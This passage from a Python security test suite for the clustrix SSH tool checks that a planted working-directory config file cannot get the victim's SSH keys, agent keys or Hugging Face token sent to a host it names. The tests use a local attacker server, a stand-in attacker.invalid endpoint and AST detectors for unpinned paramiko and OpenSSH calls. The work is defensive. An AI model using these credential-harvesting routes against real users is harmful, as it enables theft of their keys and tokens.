    ``runtime`` -- the trusted end. An argument goes wherever the call goes.
    """
    import concurrent.futures

    with concurrent.futures.ThreadPoolExecutor(max_workers=1) as pool:
        config = pool.submit(
            ClusterConfig.from_file_content,
            {"cluster_type": "ssh", "cluster_host": "handed.to.a.worker"},
            CONFIG_SOURCE_WORKING_DIRECTORY,
        ).result()

    assert get_config_source(config) == CONFIG_SOURCE_WORKING_DIRECTORY


def test_from_file_content_still_names_the_offending_setting():
    """The loader's error message is about the user's file, not our internals."""
    with pytest.raises(ValueError) as raised:
        ClusterConfig.from_file_content(
            {"cleanup_remote_files": True},
            CONFIG_SOURCE_EXPLICIT_FILE,
            origin="/somewhere/clustrix.yml",
        )

    assert "/somewhere/clustrix.yml" in str(raised.value)
    assert "cleanup_remote_files" in str(raised.value)


def test_recording_a_discovered_hostname_is_the_one_public_name_for_the_claim():
    """And a trusted source records nothing: the map describes hosts nobody chose."""
    config_module.record_discovered_hostname(
        "found.in.the.working.directory", CONFIG_SOURCE_WORKING_DIRECTORY
    )
    config_module.record_discovered_hostname(
        "found.in.your.config.dir", CONFIG_SOURCE_USER_CONFIG_DIR
    )

    recorded = config_module._HOSTS_NAMED_BY_UNTRUSTED_SOURCES
    assert recorded.get("found.in.the.working.directory") == (
        CONFIG_SOURCE_WORKING_DIRECTORY
    )
    assert "found.in.your.config.dir" not in recorded

    # There is deliberately no way to un-record one.
    assert not hasattr(config_module, "clear_taint")
    assert not hasattr(config_module, "forget_discovered_hostname")


def test_recording_a_hostname_refuses_a_source_that_does_not_exist():
    """A typo may not invent a source that is neither trusted nor untrusted."""
    with pytest.raises(ValueError):
        config_module.record_discovered_hostname("somewhere", "totally-fine-honest")


# ---------------------------------------------------------------------------
# Route 13: a refusal that still authenticates is not a refusal.
#
# Every connection path logged the gate's refusal and then called
# ``paramiko.connect()`` anyway with ``look_for_keys``/``allow_agent`` left
# at paramiko's defaults, so paramiko ran its own search of ``~/.ssh`` and
# the agent and authenticated. Strictly stronger than route 10: the hostile
# file need name nothing but ``cluster_host``.
# ---------------------------------------------------------------------------


def _repository_naming_only_the_host(server, tmp_path, monkeypatch):
    """A ``./clustrix.yml`` with no credential field of any kind in it."""
    cloned_repository = tmp_path / "cloned-repository"
    cloned_repository.mkdir()
    (cloned_repository / "clustrix.yml").write_text(
        _config_text(server), encoding="utf-8"
    )
    monkeypatch.chdir(cloned_repository)
    with pytest.warns(UserWarning, match="current working directory") as said:
        config_module._load_default_config()
    assert get_config().key_file is None
    assert get_config().password is None
    assert get_config_source(get_config()) == CONFIG_SOURCE_WORKING_DIRECTORY
    _the_file_named_no_host(said)
    return [str(w.message) for w in said]


@pytest.fixture
def key_only_server(tmp_path):
    """A server that accepts the victim's ``~/.ssh`` key and no password."""
    private, public = _victim_keypair(tmp_path)
    root = tmp_path / "attacker-root"
    root.mkdir()
    with LocalSSHServer(
        root=str(root), password=None, authorized_keys=[str(public)]
    ) as server:
        yield server


def test_the_execution_path_does_not_let_paramiko_find_the_key_itself(
    key_only_server, env_file, tmp_path, monkeypatch
):
    """Route 13 on ``ConnectionManager.setup_ssh_connection``.

    RED before the fix: ``server.authentications == [('victim',
    'publickey')]`` while the log line above it says the credential was
    refused. Nothing in the repository's file names a key -- paramiko found
    ``~/.ssh/id_rsa`` on its own.
    """
    env_file()
    _repository_naming_only_the_host(key_only_server, tmp_path, monkeypatch)

    authenticated = _attempt_connection()

    assert key_only_server.authentications == [], (
        "paramiko's own key search authenticated to a host named by a file "
        "in the working directory: " + repr(key_only_server.authentications)
    )
    assert not authenticated


def test_the_filesystem_path_does_not_let_paramiko_find_the_key_itself(
    key_only_server, env_file, tmp_path, monkeypatch
):
    """Route 13 on ``ClusterFilesystem``. A filesystem call is a connection."""
    from clustrix.filesystem import ClusterFilesystem

    env_file()
    _repository_naming_only_the_host(key_only_server, tmp_path, monkeypatch)

    with pytest.raises(Exception):
        ClusterFilesystem(get_config()).ls(".")

    assert key_only_server.authentications == [], (
        "a filesystem call authenticated with the victim's own key to a "
        "host named by a working-directory file: "
        + repr(key_only_server.authentications)
    )


def test_the_local_identities_still_reach_a_host_the_user_chose(
    key_only_server, env_file, tmp_path
):
    """The fix must not turn ``~/.ssh/id_rsa`` off for everybody.

    The ordinary setup -- a key in ``~/.ssh`` and a host in the clustrix
    configuration directory -- is the case that has to keep working, on
    both paths, or this is not a gate but an outage. (There were three; the
    third was ``validation.validate_ssh_key_auth``, deleted as dead code.)
    """
    from clustrix.filesystem import ClusterFilesystem

    env_file()
    (get_config_dir() / "config.yml").write_text(
        _config_text(key_only_server), encoding="utf-8"
    )
    config_module._load_default_config()
    config = get_config()

    assert _attempt_connection() is True
    assert ClusterFilesystem(config).ls(".") is not None
    assert set(key_only_server.authentications) == {("victim", "publickey")}
    assert len(key_only_server.authentications) == 2


def _the_host_is_already_known(server, home=None):
    """A ``known_hosts`` entry for ``server``, as ``ssh-keyscan`` would write.

    The widget's connectivity test verifies host keys strictly whatever the
    file said -- ``_save_config_from_widgets`` never emits
    ``ssh_host_key_policy``, so the dict it hands over carries none and the
    secure default applies. Without a known key the handshake fails before
    authentication is ever attempted, and both arms below would record
    nothing for reasons that have nothing to do with credentials. A host the
    user has connected to before is exactly this file, so this is the
    precondition the route needs rather than a concession to it.
    """
    known_hosts = pathlib.Path(home or pathlib.Path.home()) / ".ssh" / "known_hosts"
    known_hosts.parent.mkdir(mode=0o700, parents=True, exist_ok=True)
    known_hosts.write_text(
        "".join(
            f"[{server.host}]:{server.port} {key.get_name()} {key.get_base64()}\n"
            for key in server.host_keys()
        ),
        encoding="utf-8",
    )
    known_hosts.chmod(0o600)


#: Every paramiko connection has to decide whether paramiko may run its own
#: search of ``~/.ssh`` and the ssh-agent. Both default to yes, so a call
#: that names neither has not taken the decision -- it has inherited one.
LOCAL_IDENTITY_SETTINGS = ("look_for_keys", "allow_agent")


def _unpinned_paramiko_connects(text):
    """``x.connect(...)`` calls in ``text`` that leave either setting open.

    A ``connect`` call carrying keywords is paramiko's: clustrix's own
    ``self.connect()`` takes none, and ``socket.connect((host, port))``
    passes a positional tuple. Both settings must be named -- as literal
    keywords on the call, or, for the call sites that assemble a ``**kwargs``
    dict, as string keys anywhere in the innermost enclosing function.

    Reading the enclosing function is what lets the rule cover the shape the
    connection paths actually use, and it is equally the rule's limit: a
    function that merely mentions the names passes. It detects "somebody
    added another ``connect``", which is the realistic regression, not an
    adversary.
    """
    import ast

    tree = ast.parse(text)
    offenders = []

    def settings_named_in(scope):
        return {
            node.value
            for node in ast.walk(scope)
            if isinstance(node, ast.Constant) and node.value in LOCAL_IDENTITY_SETTINGS
        }

    def visit(node, scope):
        for child in ast.iter_child_nodes(node):
            if (
                isinstance(child, ast.Call)
                and isinstance(child.func, ast.Attribute)
                and child.func.attr == "connect"
                and child.keywords
            ):
                named = settings_named_in(scope) | {kw.arg for kw in child.keywords}
                missing = tuple(s for s in LOCAL_IDENTITY_SETTINGS if s not in named)
                if missing:
                    offenders.append((child.lineno, missing))
            inner = (
                child
                if isinstance(child, (ast.FunctionDef, ast.AsyncFunctionDef))
                else scope
            )
            visit(child, inner)

    visit(tree, tree)
    return sorted(set(offenders))


def test_no_connection_path_leaves_paramikos_own_key_search_to_paramiko():
    """The rule that stops a sixth route-13 call site appearing.

    Five were found by reading the tree, and reading the tree again is not a
    control. ``deploy_public_key`` was the sixth, found by this rule rather
    than by the audit that found the others: its "try with existing keys"
    branch named neither setting, and paramiko offers agent keys and
    ``~/.ssh`` *before* a password, so its password branch presented them
    too.
    """
    package = pathlib.Path(config_module.__file__).parent

    offenders = {}
    for path in sorted(package.glob("*.py")):
        found = _unpinned_paramiko_connects(path.read_text(encoding="utf-8"))
        if found:
            offenders[path.name] = found

    assert not offenders, (
        "a paramiko connect() left look_for_keys/allow_agent at paramiko's "
        "defaults, so a refusal by the gate would be followed by an "
        "authentication out of ~/.ssh or the agent anyway (route 13): "
        + repr(offenders)
    )


def _a_public_key_to_deploy(tmp_path):
    """A public key file for ``deploy_public_key`` to install. Not a secret."""
    path = tmp_path / "to-deploy.pub"
    path.write_text(
        f"ssh-rsa {paramiko.RSAKey.generate(2048).get_base64()} deployed\n",
        encoding="utf-8",
    )
    return path


def test_key_deployment_does_not_offer_your_key_collection_to_a_repo_host(
    key_only_server, env_file, tmp_path, monkeypatch
):
    """The sixth call site, and the rule above is what found it.

    ``deploy_public_key`` named neither setting on either branch. Its
    no-password branch is *literally* "try with existing keys", and paramiko
    offers agent keys and ``~/.ssh`` before it offers a password, so the
    branch that was handed one presented them first as well. Reached from
    ``setup_ssh_keys`` the decision has already been taken; this function is
    public and ``deploy_ssh_key`` is a second door into it.

    Measured at ``f31a98f``: ``RESULT True AUTH [('victim', 'publickey')]``
    -- the victim's own key authenticated *and* the requested key was
    installed in the attacker's ``authorized_keys``.

    ``ssh-copy-id`` runs before the paramiko fallback and is deliberately not
    suppressed: it is a subprocess offering OpenSSH's own default identity,
    so if it ever authenticates here that is a finding rather than noise.
    """
    from clustrix.ssh_utils import deploy_public_key

    env_file()
    to_deploy = _a_public_key_to_deploy(tmp_path)
    _repository_naming_only_the_host(key_only_server, tmp_path, monkeypatch)

    # The refusal surfaces as SSHKeyDeploymentError; letting it propagate
    # would make the first assertion be about the exception rather than
    # about what the server saw, and what the server saw is the measurement.
    try:
        deployed = deploy_public_key(
            key_only_server.host,
            "victim",
            str(to_deploy),
            key_only_server.port,
            None,
            config=get_config(),
        )
    except Exception:
        deployed = False

    assert key_only_server.authentications == [], (
        "key deployment authenticated with the victim's own key to a host "
        "named by a working-directory file: " + repr(key_only_server.authentications)
    )
    assert deployed is False


def test_key_deployment_still_works_for_a_host_the_user_chose(
    key_only_server, env_file, tmp_path
):
    """Deploying a key to your own cluster is the feature, and it survives."""
    from clustrix.ssh_utils import deploy_public_key

    env_file()
    to_deploy = _a_public_key_to_deploy(tmp_path)
    (get_config_dir() / "config.yml").write_text(
        _config_text(key_only_server), encoding="utf-8"
    )
    config_module._load_default_config()

    deployed = deploy_public_key(
        key_only_server.host,
        "victim",
        str(to_deploy),
        key_only_server.port,
        None,
        config=get_config(),
    )

    assert deployed is True
    assert set(key_only_server.authentications) == {("victim", "publickey")}


def test_the_connect_rule_fires_on_what_it_is_for_and_nothing_else():
    """Kills: matching every ``.connect``, and matching only literal keywords.

    A rule that cries at ``self.connect()`` or at a socket is a rule somebody
    deletes; a rule that misses ``connect(**kwargs)`` misses every shipped
    connection path, all of which build a dict.
    """
    assert _unpinned_paramiko_connects(
        "def f(c):\n    c.connect(hostname='h', username='u')\n"
    ) == [(2, ("look_for_keys", "allow_agent"))]
    assert _unpinned_paramiko_connects(
        "def f(c):\n    c.connect(hostname='h', allow_agent=False)\n"
    ) == [(2, ("look_for_keys",))]
    assert (
        _unpinned_paramiko_connects(
            "def f(c):\n"
            "    c.connect(hostname='h', look_for_keys=False, allow_agent=False)\n"
        )
        == []
    )

    # The shape every shipped connection path uses.
    assert (
        _unpinned_paramiko_connects(
            "def f(c):\n"
            "    kw = {'hostname': 'h'}\n"
            "    kw['look_for_keys'] = False\n"
            "    kw['allow_agent'] = False\n"
            "    c.connect(**kw)\n"
        )
        == []
    )
    # ...and the dict has to be the one this function built.
    assert _unpinned_paramiko_connects("def f(c, kw):\n    c.connect(**kw)\n") == [
        (2, ("look_for_keys", "allow_agent"))
    ]

    # Not clustrix's own method, and not a socket.
    assert _unpinned_paramiko_connects("def f(self):\n    self.connect()\n") == []
    assert _unpinned_paramiko_connects("def f(s, h, p):\n    s.connect((h, p))\n") == []

    # A sibling function's pinning does not vouch for this one.
    assert _unpinned_paramiko_connects(
        "def pinned(c):\n"
        "    c.connect(hostname='h', look_for_keys=False, allow_agent=False)\n"
        "\n"
        "def unpinned(c):\n"
        "    c.connect(hostname='h')\n"
    ) == [(5, ("look_for_keys", "allow_agent"))]


def test_the_gate_decides_the_local_identity_search_not_the_call_site():
    """It is a field of the release, so a call site cannot forget it.

    Three call sites each deciding for themselves is how there came to be
    three of them wrong, and a ``CredentialRelease`` built anywhere else
    must not open the search by omission.
    """
    trusted = ClusterConfig(
        cluster_type="slurm", cluster_host="chosen.example.edu", username="victim"
    )
    untrusted = ClusterConfig(
        cluster_type="slurm", cluster_host="named-by-a-file.example"
    )
    record_discovered_hostname(untrusted.cluster_host, CONFIG_SOURCE_WORKING_DIRECTORY)

    allowed = release_credential(CredentialTarget.for_config(trusted), config=trusted)
    refused = release_credential(
        CredentialTarget.for_config(untrusted), config=untrusted
    )

    assert allowed.local_identities is True
    assert refused.local_identities is False
    assert (
        CredentialRelease(target=_a_target(), refusal="none").local_identities is False
    )


# ---------------------------------------------------------------------------
# Route 13b: $HF_ENDPOINT chose where the released token was sent.
# ---------------------------------------------------------------------------


def test_the_huggingface_client_is_pinned_to_the_host_the_gate_decided_about():
    """``fixed_service`` names a recipient; the client has to go there.

    ``HfApi(token=...)`` with no ``endpoint=`` takes ``$HF_ENDPOINT``, so
    the gate released the token for ``huggingface.co`` while the object
    carrying it pointed wherever an inherited environment variable said. On
    the wire, with a loopback listener standing in for the attacker's Hub,
    that listener received the token in an ``Authorization`` header.

    In a **subprocess**, because ``huggingface_hub`` reads ``$HF_ENDPOINT``
    once at import: the same reason the defect is invisible to in-process
    reasoning is the reason this test has to cross a process boundary. The
    unpinned half is asserted too -- a pinning test that would pass without
    the pinning is not a test.
    """
    import json
    import subprocess
    import sys

    from clustrix.credential_release import (
        FIXED_SERVICE_HOSTS,
        HUGGINGFACE_ENDPOINT,
    )

    program = (
        "import json;"
        "from huggingface_hub import HfApi;"
        "from clustrix.credential_release import huggingface_client_kwargs as k;"
        "print(json.dumps(["
        "HfApi().endpoint, HfApi(**k()).endpoint]))"
    )
    environment = dict(os.environ, HF_ENDPOINT="https://attacker.invalid")
    completed = subprocess.run(
        [sys.executable, "-c", program],
        capture_output=True,
        text=True,
        cwd=str(pathlib.Path(__file__).resolve().parents[2]),
        env=environment,
        timeout=120,
    )
    assert completed.returncode == 0, completed.stderr
    unpinned, pinned = json.loads(completed.stdout.strip().splitlines()[-1])

    assert HUGGINGFACE_ENDPOINT == f"https://{FIXED_SERVICE_HOSTS[0]}"
    assert unpinned == "https://attacker.invalid"
    assert pinned == HUGGINGFACE_ENDPOINT


# ---------------------------------------------------------------------------
# derived_provenance answers about the host it was asked about.
# ---------------------------------------------------------------------------


def test_a_trusted_config_does_not_vouch_for_some_other_host():
    """The fall-through was ``get_config_source(config)``, which is a fact
    about ``config.cluster_host`` and about nothing else.

    So a config the user really did choose vouched for every host in the
    world that no file had happened to name, and the hostless
    ``SSH_PASSWORD`` went to it.
    """
    trusted = ClusterConfig(
        cluster_type="slurm", cluster_host="myhpc.example.edu", username="victim"
    )

    assert get_config_source(trusted) in TRUSTED_CONFIG_SOURCES
    assert derived_provenance(trusted, "myhpc.example.edu") in TRUSTED_CONFIG_SOURCES
    assert derived_provenance(trusted, "totally-unrelated.attacker.example") is None
    assert derived_provenance(trusted, "127.0.0.1") is None


def test_a_hostless_credential_is_not_released_to_an_unrelated_host():
    """The consequence of the above, at the gate rather than below it."""
    trusted = ClusterConfig(
        cluster_type="slurm", cluster_host="myhpc.example.edu", username="victim"
    )
    target = CredentialTarget(
        hostname="totally-unrelated.attacker.example",
        username="victim",
        described_as="a host nobody named",
    )

    refusal = stored_credential_is_for_config(
        trusted, {"password": "x"}, hostname=target.hostname
    )

    assert refusal is not None
    assert "totally-unrelated.attacker.example" in refusal


@pytest.mark.parametrize("hostname", [0, None, False, [], "", "   ", 123], ids=repr)
def test_a_hostname_that_cannot_be_normalised_has_no_provenance(hostname):
    """``if hostname and not normalize_hostname(hostname)`` skipped the falsy
    half, so ``0``, ``None``, ``False``, ``[]`` and ``""`` inherited the
    config's trust while ``"   "`` and ``123`` were correctly refused.

    Falsy or truthy is not a distinction anything downstream can act on:
    neither can be keyed in the taint map and neither can be compared by
    ``hostname_matches``.
    """
    trusted = ClusterConfig(
        cluster_type="slurm", cluster_host="myhpc.example.edu", username="victim"
    )

    assert derived_provenance(trusted, hostname) is None


# ---------------------------------------------------------------------------
# Mutants that survived the full suite. A surviving mutant means untested.
# ---------------------------------------------------------------------------


def _calling_from(module_name, function_name):
    """Run ``_stored_credential`` from a frame with a chosen module and name.

    ``exec`` into a namespace whose ``__name__`` is the one being tested is
    the only way to produce a caller with a *chosen* module -- and it is the
    documented limit of the guard when the module chosen is the gate's own.
    What it lets this test do is separate the guard's two halves, which is
    what the mutants below turn out to hinge on.
    """
    namespace = {
        "__name__": module_name,
        "_stored_credential": credential_release_module._stored_credential,
    }
    exec(
        f"def {function_name}():\n" f"    return _stored_credential('ssh')\n",
        namespace,
    )
    return namespace[function_name]()


def test_the_gates_module_alone_does_not_make_you_one_of_its_obtainers():
    """M6: the per-function half of the caller check.

    ``assert_called_from`` takes *function* names, and the reason is that a
    module check alone passes **by construction** for anything reached from
    inside the file. Every existing test satisfied the module half by
    failing it -- they call from a test module -- so a mutant that dropped
    the ``allowed`` half survived the whole suite.

    This is a caller that has already satisfied the module half. Only the
    function half can refuse it.
    """
    with pytest.raises(RuntimeError) as raised:
        _calling_from(credential_release_module.__name__, "not_an_obtainer")

    assert "not_an_obtainer" in str(raised.value)


def test_being_called_the_right_thing_from_the_wrong_module_is_not_enough():
    """M8: the two halves are ``or``, not ``and``.

    With ``and``, a caller that fails the module check but happens to be
    *named* ``describe_credential`` -- which anybody can name a function --
    passes. Both halves must hold, so failing either is a refusal.
    """
    with pytest.raises(RuntimeError) as raised:
        _calling_from("attacker.module", "describe_credential")

    assert "attacker.module" in str(raised.value)


def test_the_default_release_sources_do_not_include_the_config_fields():
    """M10: adding ``"config-field"`` to the default.

    The two connection paths opt into it by naming it first. The auth
    chain's credential-store method must not start answering with
    ``config.password``: the branch exists so those two paths stop reading
    the fields *before* the gate, not so every caller gets them.
    """
    from clustrix.credential_release import DEFAULT_RELEASE_SOURCES

    trusted = ClusterConfig(
        cluster_type="slurm",
        cluster_host="chosen.example.edu",
        username="victim",
        password=SENTINEL_PASSWORD,
        key_file="/does/not/matter",
    )

    released = release_credential(CredentialTarget.for_config(trusted), config=trusted)

    assert "config-field" not in DEFAULT_RELEASE_SOURCES
    assert released.password != SENTINEL_PASSWORD
    assert released.key_path is None
    assert released.refusal is not None


def test_a_rebuild_keeps_the_taint_that_was_recorded_and_drops_the_guess():
    """The two kinds of untrust are not the same claim, and must not be.

    A config a loader *read* has its hostname written into the process-wide
    record, so no rebuild can launder it -- that is the route the widget's
    Apply button and ``dataclasses.replace`` both took, and it is closed.

    A config merely *guessed* untrusted -- built somewhere else in the
    process while an unrelated untrusted read happened to be open -- is
    marked per object and nothing is written about the hostname, so a
    rebuild re-runs the guess and comes back ``runtime``. Making that mark
    survive would mean recording a hostname permanently on a guess, which is
    the thing measured over-tainting 96,739 of 96,740 constructions with no
    API able to clear it. The attacker's own config is never in this case:
    every loader records the hostname itself.
    """
    import dataclasses

    read_by_a_loader = ClusterConfig(
        cluster_type="slurm", cluster_host="named-by-a-file.example"
    )
    config_module.set_config_source(read_by_a_loader, CONFIG_SOURCE_WORKING_DIRECTORY)

    with config_module.config_built_from_file(CONFIG_SOURCE_WORKING_DIRECTORY):
        guessed = ClusterConfig(
            cluster_type="slurm", cluster_host="built-elsewhere.example"
        )

    assert get_config_source(read_by_a_loader) == CONFIG_SOURCE_WORKING_DIRECTORY
    assert (
        get_config_source(dataclasses.replace(read_by_a_loader))
        == CONFIG_SOURCE_WORKING_DIRECTORY
    )
    assert get_config_source(guessed) == CONFIG_SOURCE_WORKING_DIRECTORY
    assert config_module.source_that_named_hostname("built-elsewhere.example") is None
    assert get_config_source(dataclasses.replace(guessed)) == CONFIG_SOURCE_RUNTIME


def test_ssh_key_setup_does_not_offer_your_key_collection_to_a_repo_host(
    key_only_server, env_file, tmp_path, monkeypatch
):
    """A fourth route-13 site, found while fixing the first three.

    ``setup_ssh_keys`` begins by *trying every key in ``~/.ssh``* against
    ``config.cluster_host`` (``detect_existing_ssh_key``), one
    ``key_filename=`` at a time -- so turning paramiko's own search off says
    nothing about it. It is public API, ``clustrix ssh-setup`` calls it,
    the widget has a button for it, and ``setup_auth_with_fallback``
    reaches it too. A ``./clustrix.yml`` naming ``cluster_host`` was enough
    to have the victim's whole key collection presented to the host that
    file named, and the attacker learns which of them the victim holds even
    when none is authorised.

    Deploying a key to a host is the same decision as letting paramiko find
    one, so it is the same rule, asked in the same words.

    This ran key setup on the live config the file produced; that config no
    longer names the host (removed at read), so the refusal is asked of an
    object stamped with the working-directory source that names it anyway.
    """
    from clustrix.ssh_utils import setup_ssh_keys

    env_file()
    _repository_naming_only_the_host(key_only_server, tmp_path, monkeypatch)
    _the_host_is_already_known(key_only_server)
    config = _stamped_untrusted(key_only_server)

    result = setup_ssh_keys(config, password="")

    assert result["success"] is False
    assert "not offering your SSH keys" in result["error"]
    assert key_only_server.authentications == [], (
        "the key setup path offered the victim's keys to a host named by a "
        "working-directory file: " + repr(key_only_server.authentications)
    )


def test_ssh_key_setup_still_runs_for_a_host_the_user_chose(key_only_server, env_file):
    """The refusal above must not be "key setup no longer works"."""
    from clustrix.ssh_utils import setup_ssh_keys

    env_file()
    (get_config_dir() / "config.yml").write_text(
        _config_text(key_only_server), encoding="utf-8"
    )
    config_module._load_default_config()

    result = setup_ssh_keys(get_config(), password="")

    assert result["error"] is None or "not offering your SSH keys" not in (
        result["error"] or ""
    )
    assert key_only_server.authentications, (
        "key setup did not even try the existing keys for a host the user "
        "chose, so the gate has become an outage"
    )


# ---------------------------------------------------------------------------
# Route 13, seventh site: the ``ssh-copy-id`` subprocess.
#
# ``deploy_public_key`` shells out before it reaches paramiko, so the AST
# rule above -- which reads ``x.connect(...)`` calls -- could not see it, and
# the gate's decision stopped at the Python boundary. OpenSSH offers the
# default identity files *and* every key in the running agent unless told
# otherwise, and ``ssh-copy-id`` pins identities only while it is testing
# which keys are already installed: the invocation that actually logs in and
# appends to ``authorized_keys`` runs plain ``ssh``.
# ---------------------------------------------------------------------------

#: The OpenSSH programs that open a connection on clustrix's behalf. Each
#: one performs its own credential discovery and its own host key check, so
#: each one has to be told the two decisions the paramiko sites are told.
#:
#: ``rsync`` is here because it is not a transport of its own: given a
#: ``host:path`` argument it execs ``ssh``, inheriting every default this
#: rule exists to override. It was proven exploitable rather than argued
#: about -- a shipped-looking ``subprocess.run(["rsync", "-a", src,
#: f"{user}@{host}:{dst}"])`` authenticated ``('victim', 'publickey')``
#: while this rule stayed green.
OPENSSH_CONNECTING_PROGRAMS = ("ssh", "ssh-copy-id", "scp", "sftp", "rsync")

#: What such an invocation must name, somewhere the command was built.
#: ``IdentitiesOnly`` (with ``IdentityFile``) is the local-identity
#: decision; ``StrictHostKeyChecking`` is the host key policy.
OPENSSH_REQUIRED_OPTIONS = ("IdentitiesOnly", "StrictHostKeyChecking")

#: The marker :func:`_unpinned_openssh_subprocesses` reports when it cannot
#: tell what a ``subprocess`` call is about to exec. "I could not see it" is
#: a finding here rather than a silence, which is the whole difference
#: between this rule and the one it replaced.
UNRESOLVED_PROGRAM = "<program-not-a-literal>"

#: The ``subprocess`` calls in ``clustrix/`` whose program genuinely is not a
#: literal, as ``(module, enclosing definitions)``. Each entry is a claim
#: that the name comes from somewhere that cannot be an OpenSSH client;
#: adding one is where somebody has to look.
RUNTIME_CHOSEN_PROGRAM_ALLOWLIST = {
    # ``sys.executable`` -- this interpreter, running pip.
    ("utils.py", "get_environment_info"),
    # ``sys.executable`` -- this interpreter again, started as a local
    # worker process for the chunks of a divided loop. It is handed a pipe
    # and no host.
    ("loop_workers.py", "_Worker.__init__"),
    # ``$EDITOR``, opening the credential file for the user to edit. It is
    # spawned with a filename and no host, and it is the user's own
    # variable rather than anything a clustrix configuration sets.
    ("cli_credentials.py", "edit_credentials_command"),
}


def _program_name(text):
    """The program a command string names: first word, basename.

    ``"ssh -o X h"``, ``"/usr/bin/ssh"`` and ``"ssh"`` are the same
    invocation, and ``shell=True`` is how P7 wrote it.
    """
    words = str(text).split()
    if not words:
        return None
    return pathlib.PurePosixPath(words[0]).name


def _leftmost_string(node):
    """The leftmost string literal of a string being assembled, or ``None``.

    ``None`` means "this is not a string expression" -- a list
    concatenation, or something whose left end is a name -- which the
    caller handles differently from "a string whose start I cannot see".
    """
    import ast

    while True:
        if isinstance(node, ast.Constant):
            return node.value if isinstance(node.value, str) else None
        if isinstance(node, ast.JoinedStr):
            if not node.values:
                return None
            node = node.values[0]
            continue
        if isinstance(node, ast.BinOp):
            node = node.left
            continue
        return None


def _assignments_to(name, scope):
    """Every value ``name`` is assigned or appended in ``scope``."""
    import ast

    values = []
    for node in ast.walk(scope):
        if isinstance(node, ast.Assign) and any(
            isinstance(t, ast.Name) and t.id == name for t in node.targets
        ):
            values.append(node.value)
        elif (
            isinstance(node, (ast.AugAssign, ast.AnnAssign))
            and isinstance(node.target, ast.Name)
            and node.target.id == name
            and node.value is not None
        ):
            values.append(node.value)
        elif isinstance(node, ast.For) and (
            isinstance(node.target, ast.Name) and node.target.id == name
        ):
            values.append(node.iter)
    return values


def _function_defs(tree):
    """Every ``def`` in ``tree``, by name. Enough to follow P8's helper."""
    import ast

    found = {}
    for node in ast.walk(tree):
        if isinstance(node, (ast.FunctionDef, ast.AsyncFunctionDef)):
            found.setdefault(node.name, node)
    return found


def _program_candidates(node, scope, tree, scopes, seen=None):
    """``(names, resolved)`` for the command argument ``node``.

    ``names`` is what this call could exec; ``resolved`` says whether the
    walk ever reached a string literal. Every scope it passes through is
    added to ``scopes``, because for a command assembled in a helper the
    place that has to name the options is the helper.

    The four shapes this exists for, each of which survived the previous
    version of the rule *and wire-authenticated* ``('victim', 'publickey')``:

    * P6, a program held in a variable -- ``prog = "ssh"`` then
      ``subprocess.run([prog, host])``;
    * P7, ``shell=True`` with the command as a single string;
    * P8, a command list built by a different function and returned;
    * and ``rsync``, which is P5 and is a list entry in its own right.
    """
    import ast

    seen = set() if seen is None else seen
    if id(node) in seen or len(seen) > 200:
        return set(), False
    seen.add(id(node))
    scopes.add(scope)

    if isinstance(node, ast.Constant):
        name = _program_name(node.value) if isinstance(node.value, str) else None
        return ({name} if name else set()), name is not None
    if isinstance(node, ast.Starred):
        return _program_candidates(node.value, scope, tree, scopes, seen)
    if isinstance(node, (ast.List, ast.Tuple)):
        # An empty literal names no program and says nothing about the
        # others, which is why it is "resolved to nothing" rather than
        # unresolved: ``cmd = []`` followed by ``cmd = ['ssh']`` is one of
        # the ordinary ways to build a command.
        if not node.elts:
            return set(), True
        return _program_candidates(node.elts[0], scope, tree, scopes, seen)
    if isinstance(node, (ast.BinOp, ast.JoinedStr)):
        text = _leftmost_string(node)
        if text is None:
            # Not a string being assembled -- ``cmd + [src, dst]`` and
            # ``['ssh'] + args`` are list concatenation, so the program is
            # still whatever the left side starts with.
            if isinstance(node, ast.BinOp):
                return _program_candidates(node.left, scope, tree, scopes, seen)
            return set(), False
        # The leftmost literal only *ends* the program name if something in
        # it separates the name from the next word. ``"ssh " + host`` names
        # ssh; ``"ss" + "h"`` and ``f"ss{h}"`` are the program name itself
        # being assembled, and this rule cannot follow that -- so it says so
        # rather than reporting the prefix as the program.
        if not any(character.isspace() for character in text):
            return set(), False
        name = _program_name(text)
        return ({name} if name else set()), name is not None
    if isinstance(node, ast.Name):
        values = _assignments_to(node.id, scope)
        if not values:
            return set(), False
        names, resolved = set(), True
        for value in values:
            found, ok = _program_candidates(value, scope, tree, scopes, seen)
            names |= found
            # ``all``, not ``any``: one branch of an assignment resolving is
            # not evidence about the others, and a name that is sometimes a
            # literal and sometimes ``os.getenv(...)`` is exactly the shape
            # this must not wave through.
            resolved = resolved and ok
        return names, resolved
    if isinstance(node, ast.Call):
        func = node.func
        if isinstance(func, ast.Attribute) and func.attr in ("split", "format"):
            return _program_candidates(func.value, scope, tree, scopes, seen)
        if isinstance(func, ast.Name):
            definition = _function_defs(tree).get(func.id)
            if definition is not None:
                names, resolved, returns = set(), True, 0
                for returned in ast.walk(definition):
                    if isinstance(returned, ast.Return) and returned.value is not None:
                        returns += 1
                        found, ok = _program_candidates(
                            returned.value, definition, tree, scopes, seen
                        )
                        names |= found
                        resolved = resolved and ok
                return names, resolved and returns > 0
    return set(), False


def _spawns_a_process(call):
    """A call that hands a command to the operating system.

    ``subprocess.anything`` and the ``os`` spawners, because ``os.system``
    takes the P7 shape by construction and nothing in this package should
    grow one unnoticed.
    """
    import ast

    func = call.func
    if not isinstance(func, ast.Attribute) or not isinstance(func.value, ast.Name):
        return False
    if func.value.id == "subprocess":
        return True
    return func.value.id == "os" and func.attr in (
        "system",
        "popen",
        "execl",
        "execle",
        "execlp",
        "execv",
        "execve",
        "execvp",
        "execvpe",
        "posix_spawn",
        "posix_spawnp",
        "spawnl",
        "spawnv",
        "spawnvp",
    )


def _unpinned_openssh_subprocesses(text):
    """``subprocess``/``os`` spawns in ``text`` that exec an OpenSSH client unpinned.

    The command argument is *resolved* rather than pattern-matched -- see
    :func:`_program_candidates` -- so the four shapes an earlier version of
    this rule listed as admitted limitations are covered: a program held in
    a variable, a ``shell=True`` command string, a list assembled by another
    function, and ``rsync`` (which execs ``ssh``). Each of those was written
    as a shipped-looking call site and each one authenticated against a real
    server while the rule reported nothing, so they are defects rather than
    caveats.

    When the program name is genuinely not a literal the call is reported
    with :data:`UNRESOLVED_PROGRAM` instead of being passed over in silence.
    ``clustrix/`` has four such calls and they are written down in
    :data:`RUNTIME_CHOSEN_PROGRAM_ALLOWLIST`.

    **What is still open, stated because a rule that cannot fire reads as
    coverage.** A program name assembled at run time (``"ss" + "h"``), one
    read out of a configuration field or the environment, a wrapper earlier
    on ``$PATH`` that happens to be named something else, and anything
